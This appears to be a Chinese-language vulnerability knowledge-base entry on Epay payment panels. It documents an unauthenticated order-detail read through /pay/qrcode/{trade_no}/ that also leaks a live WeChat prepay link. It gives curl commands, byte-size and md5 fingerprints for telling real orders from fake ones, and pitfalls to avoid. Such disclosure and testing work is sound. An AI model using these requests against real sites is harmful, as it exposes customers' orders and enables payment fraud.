# 易支付 /pay/qrcode/{trade_no}/ 零鉴权订单详情读取 + 微信预支付串下发

## 前置
- 目标为易支付（彩虹易支付/epay）系面板，`/pay/qrcode/{trade_no}/` 可达。
- **必须直连源站**：`curl -sk --noproxy '*' --resolve <host>:443:<origin_ip>`；走代理会 TLS EOF 或被边缘改写 → 全阴性假结论。
- 零账号 / 零 Cookie / 零 Authorization / 零签名 / 零 Referer；只读 GET。
- 桌面 Chrome UA；`--max-redirs 0`；串行 ≥3s。
- 需要一个 19 位贸易单号：真实单号用于读字段，伪单号用于阴性对照（**不要枚举区间**）。单号形态 `yyyyMMddHHmmss`(14) + 5 位序列。

## 0) 先标定站点自定义 404 基线（必做）
```bash
curl -sk --noproxy '*' --resolve <host>:443:<ip> \
  "https://<host>/zzz-<rand>-nonexistent.php" -w '\n[%{http_code} %{size_download}B]\n'
# 本例：HTTP/2 404 | 2020B | md5 8fe1101234f9a14f39707e58becc61fd | <title>404 - 页面不存在</title>
```

## 1) 阴性对照：不存在单号
```bash
curl -sk --noproxy '*' --resolve <host>:443:<ip> -m 20 --max-redirs 0 \
  "https://<host>/pay/qrcode/2099123123595999999/" -o s3_fake.body -w '%{http_code} %{size_download}\n'
# → HTTP/2 200 | 1869B | md5 4bf8a9a717e317629dcfdc428c82... | <title>站点提示信息</title>
#   正文：该订单号不存在，请返回来源地重新发起请求！
```
注意：状态码是 200，**不能**用状态码判存在性。

## 2) 主证据：真实单号
```bash
curl -sk --noproxy '*' --resolve <host>:443:<ip> -m 20 --max-redirs 0 \
  "https://<host>/pay/qrcode/2026111302053864715/" -o s4_real.body -w '%{http_code} %{size_download}\n'
# → HTTP/2 200 | 6621B | md5 e4f063842fb90525e8fa4a9c73130579 | <title>微信扫码支付</title>
```
响应体关键字段（逐字）：
```html
<div class="amount">¥0.01</div>
<dd id="productName">支付测试</dd>
<dd id="billId">2026111302053864715</dd>
<dd id="createTime">2026-11-13 02:05:38</dd>
<a class="btn-copy-link" id="copy-btn"
   data-clipboard-text="weixin://wxpay/bizpayurl?pr=5QQN86uEAYcA8B87">点我复制链接</a>
<script> var code_url = 'weixin://wxpay/bizpayurl?pr=5QQN86uEAYcA8B87'; ... </script>
<script> $.ajax({url:"/payment/check_status", data:{trade_no:"2026111302053864715"}}) </script>
```

## 三态判据（字节数 + md5 + 文案三重）
| 状态 | 码/长度 | 指纹 | 文案 |
|---|---|---|---|
| 不存在（/pay/qrcode 与 /pay/return 共用同一视图） | 200 / 1869B | md5 4bf8a9a717e317629dcfdc428c82… | 该订单号不存在，请返回来源地重新发起请求！ |
| 存在（qrcode） | 200 / 6621B | md5 e4f063842fb90525e8fa4a9c73130579 | 微信扫码支付 + 金额/商品/单号/时间/通道 |
| 站点 404 | 404 / 2020B | md5 8fe1101234f9a14f39707e58becc61fd | 404 - 页面不存在 |

同站 `/pay/return/{trade_no}/` 为第二个可分叶：不存在 200/1869B（同一 md5），存在 200/1684B / md5 9625b30038b256f17f9abd2eff6f7025 / title「支付结果」+ JS 轮询 `/payment/check_status`。
**证伪条件**：伪单号若返回 6621B 业务页，或真实单号返回 1869B，则判据不成立。

## 影响
- 持有/猜到 19 位单号（时间戳型，可定向推断）的匿名者可读：金额、商品名、建单时间、支付通道。
- 更关键：页面直接下发服务端向微信预下单后拿到的真实 `weixin://wxpay/bizpayurl?pr=...`，可复制到微信内拉起付款 → 可被用于社工核单、诱导他人向该单付款。
- 定 high（不改写金额/订单状态，故不升 critical）。

## 副作用与边界
- 该发确实触发服务端向微信侧预下单（回吐真实 bizpayurl）；按红线只记 1 发、未再追加同路径请求。
- 未扫码、未支付、未提交表单、未直接请求微信/支付宝上游接口；未碰他人订单、未枚举单号区间。
- 前置真实单号来自自建 ¥0.01 未支付测试单（`/user/testpay/init` + submit），非他人订单。

## 常见假阴性 / 坑
1. **相信状态码**：本族未部署路径常返回 200；必须用「字节数 + md5/hash + 文案」三重判据，并先标定 404 基线。
2. 走平台 mitm 代理：TLS EOF / 响应被改写 → 必须 `--noproxy '*'`，有 CDN 时 `--resolve` 钉源站。
3. 单号位数不足 19 位 → 落回格式校验分支，第三种文案，误判「无分叉」。
4. 用 `/payment/check_status` 判存在性 → 真单/伪单可能同样返回 `{"code":-1,"msg":"未付款"}`，无 oracle（同族实例实测 md5 完全相同）。
5. 跟随 302 跳转：`--max-redirs 0` 保留首跳，避免跳到微信侧拿不到本站判据。

## 关联条目（互补，非重复）
- kb#28214 / kb#28226：`/pay/return/{trade_no}/`、`/pay/pay/{trade_no}/` 的存在性 oracle（fe.i6ls.com 系，字节档不同）。
- kb#28389：fe.i6ls.com 三跳链路（/pay/jspay → /pay/submit → /pay/qrcode 14810B）。
- kb#28127 / kb#28152 / kb#27992：gold.php / cashier.php / paypage/wxtrans.php 的订单字段读取。
- 本条增量：**新版 SPA 部署 + `/pay/qrcode/` 直接回吐业务字段与真实微信预支付串**（14810B→6621B 的实例差异，判据按目标实测字节标定）。